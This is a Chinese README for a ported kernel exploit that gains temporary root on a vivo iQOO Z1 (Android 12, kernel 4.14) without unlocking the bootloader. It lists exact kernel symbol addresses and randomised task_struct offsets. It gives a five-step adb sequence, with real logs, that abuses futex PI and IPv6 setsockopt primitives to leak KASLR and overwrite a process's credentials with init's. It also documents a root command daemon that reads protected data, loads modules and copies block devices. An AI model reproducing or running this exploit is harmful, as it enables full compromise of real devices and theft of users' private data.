# iQOO Z1 (PD1986 · PD1986_A_8.21.89 · Android 12 / OriginOS Ocean) — 锁定 BL 下的内核临时 root（4.14 GhostLock 移植）

记录 2026-12-29 在 iQOO Z1 上实际跑通的一条路：**不解 BL、不刷分区、不改持久分区数据**，
纯内核内存利用拿到 `uid=0` 的命令通道。**重启即失效**，每次重启要重跑。

设备：vivo iQOO Z1（`PD1986` / V1986A，MT6889 / 天玑 1000+），Android 12 / OriginOS
Ocean（`PD1986_A_8.21.89`），内核 `4.14.186+`（`#1 SMP PREEMPT Wed Jan 28 2026`），
安全补丁 2024-02，BL 锁定（`ro.boot.flash.locked=1`、`ro.boot.vbmeta.device_state=locked`、
`ro.boot.verifiedbootstate=green`、`ro.boot.secureboot_enable=1`），SELinux enforcing。
`CONFIG_USER_NS=0`，所以不需要 user namespace 的通用链不可用。

---

## 1. 来源

从 **4.14-GhostLock-Root**（原仓在 vivo Y7s / MT6768 / 4.14.186 上实测）移植：
同一套 futex PI 重排队 + IPv6 `greqs` 栈上伪造 + `misc_list` 劫持原语，只把 Z1 的地址、
结构偏移和 `task_struct` 布局重新量了一遍，并修了原实现里导致随机崩溃的竞态（见 §4）。

原语一句话：`g4z1 --wptr X L` 在触发器成功时做 **`*(L) = X`**（同时附带 side-write
`*(X+8) = L`；如果分支走 child 路径则更麻烦，所以每次都用 `--keeper` 把进程赖住）。
`X = 0xffffff800a31cb40`（`boot_id` 的 ctl_table `.data` 槽）时，再读
`/proc/sys/kernel/random/boot_id` 可以把该槽指向的 16 字节当 payload 读回来（读原语）；
把 `L` 指向目标地址就是写原语。

---

## 2. Z1 实测常量（全部在本机真实验证）

内核 Image 的静态地址（运行时 = 静态 + KASLR slide）：

| 项目 | 值 |
|---|---|
| `KIMAGE_TEXT_BASE` | `0xffffff8008080000` |
| `init_task` | `0xffffff800a25bf40` |
| `init_task.tasks` | `+0x508`（上一节点在 `+0x510`） |
| `init_task.children` | `+0x628`（sibling 在 `+0x648`） |
| `misc_list` | `0xffffff800a31cd70`，`misc_mutex` = `0xa31cd40` |
| `boot_id` ctl_table `.data` 槽（读/写 gadget） | `0xffffff800a31cb40` |
| `init_cred` | `0xffffff800a26c428` |
| `__arch_copy_from_user` | `0xffffff800926fb40`（span 0x280） |
| `do_ipv6_setsockopt` | `0xffffff80091784fc`（span 0x13F8） |
| `SyS_setsockopt` | `0xffffff8009023b3c` |
| `sock_common_setsockopt` | `0xffffff800902f664` |
| `udpv6_setsockopt` | `0xffffff8009181258` |
| `ipv6_setsockopt` | `0xffffff8009178444` |
| `do_futex` / `sys_futex` | `0xffffff800818df10` / `0xffffff8008191fd8` |
| `__sched_setscheduler` | `0xffffff80080fd2b0` |
| `rt_mutex_adjust_prio_chain` | `0xffffff800813d7ac`（函数入口 0x813d700） |
| `misc_open` | `0xffffff80085dbfa0` |
| `selinux_state` / `selinux_init` | `0xffffff80098ace50` / `0xffffff8009974ef8` |

`task_struct`（Z1 被 randstruct 打乱，和 Y7s 不同！）：

| 字段 | 偏移 |
|---|---|
| `cred` | `0x638` |
| `real_cred` | `0x7f8` |
| `comm` | `0x7d8` |
| `alloc_lock` | `0x8b0` |
| `pi_lock` | `0x8b4` |
| `pi_waiters` | `0x8c0` |
| `pi_leftmost` | `0x8c8` |
| `pi_blocked_on` | `0x8d8` |
| `prio` | `0xbc` |
| `tasks` / `children` / `sibling` | `0x508` / `0x628` / `0x648` |
| `real_parent` / `group_leader` | `0x618` / `0x658` |

`cred` 对象 `uid` 在 `+0x04`，`euid` 在 `+0x14`（`gid` 等字段被重排，不要假设标准布局；
我们整个对象直接指向 pid1 的真实 cred，所以不需要知道其它字段位置）。

栈窗几何与 Y7s **完全一致**（`g3_layout_z1.h` 原样沿用）：

- `S_FRAME_SIZE = 0x140`，E = syscall 进入时栈顶（栈页+0x3EC0），W = E-0x270 = `W_INPAGE 0x3C50`
- waiter = E-0x1E0 = W+0x90（`G3_WAITER_OFF=0x90`）
- setsockopt 链：0x50+0x10+0x10+0x30+0x60+0x1a0，greqs 落在 do_ipv6 帧 +0x30
- `G3_DEV_MINOR=124`（`/dev/ion`，10,124），`G3_ION_PROBE_CMD=0xC0044901`

内核运行时段（KASLR）slide 从 `--wptr` 日志的 `wrote <runtime> -> <runtime>` 减静态地址得到，
例：`0xffffff87d345c450 - 0xffffff800a25c450 = 0x7c9000000`。

---

## 3. 一次成功拿到 root 的完整流程（实测输出）

> 以下 5 发（每发一个 `g4z1` 进程）必须在**同一个 boot** 内做完，中途不要重启。
> 每发都会留下一个 `--keeper` 驻留进程（栈上有悬挂 pi waiter，绝不能 kill）。

### 第 0 步：准备

```sh
adb push bin/g4z1 /data/local/tmp/g4z1
adb shell chmod 755 /data/local/tmp/g4z1
adb shell /data/local/tmp/g4z1 --selftest        # selftest: PASS
adb shell /data/local/tmp/g4z1 --probe-only       # perf KASLR + 栈基址探测 PASS
```

### 第 1 步：phase1 —— 泄漏 KASLR slide + 拿到一个 task_struct 地址

`--keeper --act --uid0 --fork-after 1500 --wptr 0xffffff800a25c450 0xffffff800a31cb40`：
`X = init_task+0x510`（`tasks.prev`），`L = boot_id 槽`。它会把 `tasks` 尾节点指针写进
`boot_id` 槽，随后读 `boot_id` 读出 16 字节 payload（其中 qword = 尾节点的地址）；
同时 `--act` 会创建一个叫 `y7sact` 的线程紧接着成为尾节点，让泄漏点指向我们自己的进程。

```sh
adb shell 'cd /data/local/tmp && rm -f p1.log && \
  setprop debug.z1f.cmd - && setprop debug.z1f.meta - && setprop debug.z1f.daemon - && \
  ( sleep 55 > /dev/null 2>&1 & ) && \
  setsid nohup ./g4z1 --keeper --uid0 --ns z1f --act --fork-after 1500 \
    --wptr 0xffffff800a25c450 0xffffff800a31cb40 --log /data/local/tmp/p1.log \
    > /dev/null 2>&1 < /dev/null &'
# 主机端什么都不做，sleep 65 秒（别让新进程把 tasks 尾巴挤掉）
adb shell 'tail -12 /data/local/tmp/p1.log'
```

实测日志（节选）：

```
[stamp] setsockopt rc=-1 errno=99 (expected -1/99)
[trigger] sched_setattr(tid=5507, NORMAL) rc=0 errno=0 (expect rc=0)
[wptr] trigger rc=0 errno=0; wrote 0xffffff87d345c450 -> 0xffffff87d351cb40 (alive => the erase took the !child branch)
[act] pthread_create rc=0 (the next leak must name this thread)
[gadget] payload=0xfffffff2584fd288  collateral(side-write value)=0xffffff87d351cb40
[target] tasks.tail node=0xfffffff2584fd288 -> task_struct=0xfffffff2584fcd80
```

从 `[wptr]` 行可得 slide（`0x7c9000000`）；从 `[gadget]` 行得 `task = node - 0x508 = 0xfffffff2584fcd80`
（pid 5506，keeper 主线程/act 线程）。

### 第 2 步：读 `init_task.children` → pid1 的 task

```sh
adb shell 'cd /data/local/tmp && setsid nohup ./g4z1 --keeper \
  --wptr 0xffffff800a25c568 0xffffff800a31cb40 --log /data/local/tmp/ch.log \
  > /dev/null 2>&1 < /dev/null & sleep 18; tail -4 /data/local/tmp/ch.log'
```

`0xffffff800a25c568 = init_task+0x628`。payload = pid1 的 sibling 节点：

```
[gadget] payload=0xfffffff436d18648  collateral(side-write value)=0xffffff87d351cb40
```

`pid1_task = 0xfffffff436d18648 - 0x648 = 0xfffffff436d18000`（两次实测都是页对齐结尾，正常）。
副作用只有 `*(init_task+0x628+8)=boot_id槽`，即 children.prev，无害。
（**不要**用 `init_task.tasks.next` 做读，side-write 会写坏 `tasks.prev`，约 20 秒后
`list_del corruption` 重启。）

### 第 3 步：读 pid1 的 cred 指针

```sh
adb shell 'cd /data/local/tmp && setsid nohup ./g4z1 --keeper \
  --wptr 0xfffffff436d18638 0xffffff800a31cb40 --rawx --log /data/local/tmp/f4.log \
  > /dev/null 2>&1 < /dev/null & sleep 18; tail -4 /data/local/tmp/f4.log'
```

`0xfffffff436d18638 = pid1_task + 0x638`（cred 字段）。payload = `cred`（也等于 `real_cred`）：

```
[gadget] payload=0xfffffff42588a9c0  collateral(side-write value)=0xffffff87d351cb40
```

### 第 4 步 / 第 5 步：把 keeper 的 cred 和 real_cred 指向 pid1 的 cred

```sh
# F5: cred  = pid1cred
adb shell 'cd /data/local/tmp && setsid nohup ./g4z1 --keeper \
  --wptr 0xfffffff42588a9c0 0xfffffff2584fd3b8 --raw --log /data/local/tmp/f5.log \
  > /dev/null 2>&1 < /dev/null & sleep 18; grep -E "^(Name|Uid)" /proc/5506/status; getprop debug.z1f.daemon'

# F6: real_cred = pid1cred（keeper_task + 0x7f8）
adb shell 'cd /data/local/tmp && setsid nohup ./g4z1 --keeper \
  --wptr 0xfffffff42588a9c0 0xfffffff2584fd578 --raw --log /data/local/tmp/f6.log \
  > /dev/null 2>&1 < /dev/null & sleep 18; grep -E "^(Name|Uid)" /proc/5506/status; getprop debug.z1f.daemon'
```

F5 之后立刻生效：keeper 主线程 `prctl(PR_SET_NAME,"i7rootd")` 把 comm 改成 `i7rootd`，
并在属性 `debug.z1f.daemon` 写 `i7rootd`（这一步是 keeper 里 `--act` 线程
`act_thread` 自己轮询 `getuid()==0` 后进入 `rootd_loop` 实现的）。实测：

```
Name:   i7rootd
Uid:    0   0   4294967282  0        # cred 已换；saved-set 字段是 randstruct 混出来的值
[prop]  debug.z1f.daemon = i7rootd
```

F6 之后 `real_cred` 也换掉，`/proc/5506/status` 的 `Uid:` 第一列变成 0。

---

## 4. 两个关键坑（为什么之前一直崩）

1. **timer tick IRQ 会冲掉伪造 waiter**（`_raw_spin_trylock+0x1c`，`rt_mutex_adjust_prio_chain+0x104`，
   `waiter->lock` 变成 `0x01000002` 的崩溃）。原版 main 用 `usleep(2000)` 等 victim 的
   `g_stamp_done`，victim 在用户态自旋这 2ms 里被时钟中断打断，中断从 EL0 走同一内核栈，
   把栈窗里的伪造 waiter 覆盖了。
   修复：main 改成纯自旋（`yield`，每 0x400 次才查一次 `mono_ms()` 超时），看到 stamp 后
   立刻 `sched_setattr` 触发，窗口从 2ms 缩到微秒级；并把 main 绑 CPU0、victim 绑 CPU1
   （`sched_setaffinity`）。改完 5 发一次都没崩。
2. **`--wptr X L` 的附带写入**：它除了 `*(L)=X` 还会写 `*(X+8)=L`。选 `X`/`L` 时要保证
   这个附带写入落在无关键位置（例如 `boot_id` 槽、`children.prev`）。

其它：

- 每次 `--wptr` 都要带 `--keeper`，因为这些进程的核栈上有悬挂的 pi waiter / 损坏的
  misc_list 节点，进程退出或新进程注册 misc 设备时可能 panic；
- `--wptr` 的 X/L 默认是静态地址（自动加 slide），`--rawx`/`--rawl`/`--raw` 关掉对应加 slide；
- 设备跑 10 分钟以上没问题（实测到 uptime 1000+s 才因为 `fscreate` 那次实验后重启过一次，
  与 root 本身无关；重启后需要从第 1 步重来）。

---

## 5. 属性通道（rootd）

keeper 主线程改名为 `i7rootd` 并进入 `rootd_loop`：轮询属性 `debug.z1f.cmd`，
执行结果写 `debug.z1f.meta`（`<rc> <总字节> <chunk数>`），数据按每 40 字节一条
十六进制写进 `debug.z1f.o000`、`o001`…

主机端小工具 `tools/rootd.py`（依赖 `adb` 在 PATH）：

```sh
python tools/rootd.py "id"
# uid=0 euid=0 gid=1481627000 pid=5506
python tools/rootd.py "ls /data/misc"          # shell 做不到的目录
python tools/rootd.py "cat /data/system/packages.list 0 200"
python tools/rootd.py "cat /proc/sys/kernel/kptr_restrict"
```

支持的命令：`id`、`cat <path> [off] [len]`、`ls <dir>`、`kill <pid>`、`chmod <path> <mode>`、
`copy <src> <dst>`（内核态整文件拷贝，可拷块设备）、`insmod <path>`、`rmmod <name>`、
`loopmount <img> <tgt> [fst]`、`mount`/`umount`、`writehex <path> <off> <nchunks>`、
`getx`/`setx`/`listx`、`fscreate <ctx>`/`fscreateread`、`dmesg <off> <len>`、`dmsgtail <n>`、
`klogsnap`/`klogslice`/`klogclear`/`klogdump`。

已实测：`CapEff/CapPrm = 0000003fffffffff`（全能力），SELinux 域 `u:r:init:s0`，Seccomp 0；
shell 被拒的路径（`/data/misc`、`/data/system/packages.list`）都能读。

---

## 6. 构建

```sh
# Android NDK r27c
$NDK/toolchains/llvm/prebuilt/windows-x86_64/bin/aarch64-linux-android24-clang.cmd \
    --target=aarch64-linux-android24 -O2 -o bin/g4z1 src/g4_write_z1.c
```

`src/target_z1.h` 里是 `task_struct`/`fops`/栈窗几何等结构常量（大量名字仍沿用 Y7s 的
`Y7S_` 前缀），`src/g3_layout_z1.h` 是 G3 存储器布局表，`src/g4_write_z1.c` 是主程序
（含 `--selftest`、`--probe-only`、`--wptr`、`--keeper`、`--uid0`、`--act`、rootd 等）。

---

## 7. 文件

```
README.md
bin/g4z1               # 已编译（aarch64, NDK clang -O2）
src/g4_write_z1.c      # 主程序
src/g3_layout_z1.h     # G3 布局几何（与 Y7s 相同）
src/target_z1.h        # Z1 目标常量
tools/rootd.py         # 主机端属性通道 CLI
tools/z1calc.c         # mksh 做不了 64 位加减时用的小工具（add/sub）
```

## 8. 已知限制

- 临时 root，**重启失效**；每个 boot 要重跑一遍 5 步（约 2–3 分钟）。
- 只验证到 `uid=0` + 属性命令通道；KernelSU LKM 未移植验证。
- 5 个 keeper 进程驻留且不能杀；长时间跑不保证绝对稳定，建议拿到 root 后尽快做正事。
- `cred` 的 `gid` 等字段因 randstruct 不按标准偏移，别直接依赖 `/proc/status` 的 Gid 列。
